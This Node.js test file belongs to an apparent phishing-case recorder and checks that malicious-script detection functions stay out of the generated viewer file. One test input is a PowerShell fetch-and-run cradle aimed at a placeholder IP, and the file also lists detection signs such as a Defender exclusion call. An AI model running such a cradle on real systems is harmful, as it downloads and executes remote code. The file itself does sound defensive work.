'use strict';
// What the recorder writes into a case does not carry the recorder's own patterns for recognising malicious scripts.
// The viewer file of a case embeds the library the viewer needs (decoding staged commands, the lure wording). That
// library also held the functions that read a served or downloaded script for what it does, with the signs they look for written out
// (PowerShell and Windows Script Host call names). On 10 Dec 2026 freshly written viewer files of small cases could no longer be
// opened on the machine they were written on, a sealed case lost its viewer file, and a build of the same viewer from the library as
// it was earlier stayed readable; taking those three functions out of the embedded library made it readable again. Why a
// machine withholds a file is that machine's business; what the recorder can do is not put text into its output that reads as the
// thing it looks for. Those functions are capture-only, so they live in a module of their own (lib/script-readers.js) that neither
// the viewer nor the page hook embeds.
const assert = require('node:assert'); const path = require('node:path');
const { buildSampleCase } = require('../lib/sample-case'); const { renderReport } = require('../lib/report');
const L = require('../lib/lure-patterns'); const SR = require('../lib/script-readers');
const s = buildSampleCase(); const html = renderReport(s.manifest, s.events, [], {});
for (const name of ['scanBodyForScriptPayload', 'psActions', 'scanScriptFileForActions']) { assert.ok(!html.includes('function ' + name), 'the viewer file does not carry ' + name); assert.equal(typeof L[name], 'undefined', 'the embedded library does not export ' + name); assert.equal(typeof SR[name], 'function', 'lib/script-readers.js exports ' + name); }
// text that came with the script readers; words the library held before them (and that a build which stays readable holds) are not listed
for (const sign of ['frombase64string', 'MSXML2', 'add-mppreference', 'ExecuteGlobal']) assert.ok(!html.includes(sign), 'the viewer file does not hold the sign ' + sign);
for (const name of ['decodeStaged', 'refang', 'scanLureText']) { assert.ok(html.includes('function ' + name), 'the viewer still has ' + name); assert.equal(typeof L[name], 'function'); }
// the page hook embeds the same library into pages: it does not carry the script readers either
const hooks = require('node:fs').readFileSync(path.join(__dirname, '..', 'lib', 'lure-patterns.js'), 'utf8'); assert.ok(!/function scanBodyForScriptPayload|function scanScriptFileForActions|function psActions/.test(hooks), 'lib/lure-patterns.js, which the page hook embeds, does not hold the script readers');
// and they still work from their own module
const J = (...p) => p.join(''); const r = SR.scanBodyForScriptPayload(J('ie', 'x (iw', 'r "http://203.0.113.9/a.ps1" -UseBasicParsing).Content')); assert.ok(r && r.actions && r.actions.fetches[0].url === 'http://203.0.113.9/a.ps1', JSON.stringify(r));
console.log(JSON.stringify({ ok: true, test: 'viewer-bundle the case viewer does not carry the script readers', viewer_chars: html.length }));
// Reduce motion: a 0.01 ms transition on every element starts a transition on each size change, and where no frame
// is drawn it never ends, so the size stays at its old value. Under reduce motion a transition takes no time at all.
{ const fs2 = require('fs'); const path2 = require('path'); for (const f of ['ui/styles.css', 'lib/viewer/viewer.css']) { const css = fs2.readFileSync(path2.join(__dirname, '..', f), 'utf8'); const m = /prefers-reduced-motion:\s*reduce\)\s*\{[^}]*\}/.exec(css); require('node:assert').ok(m && /transition-duration:0s!important/.test(m[0]) && !/transition-duration:\.?0*[1-9]/.test(m[0]), f + ' under reduce motion: ' + (m && m[0])); } }
console.log('reduce motion gives transitions no duration ok');
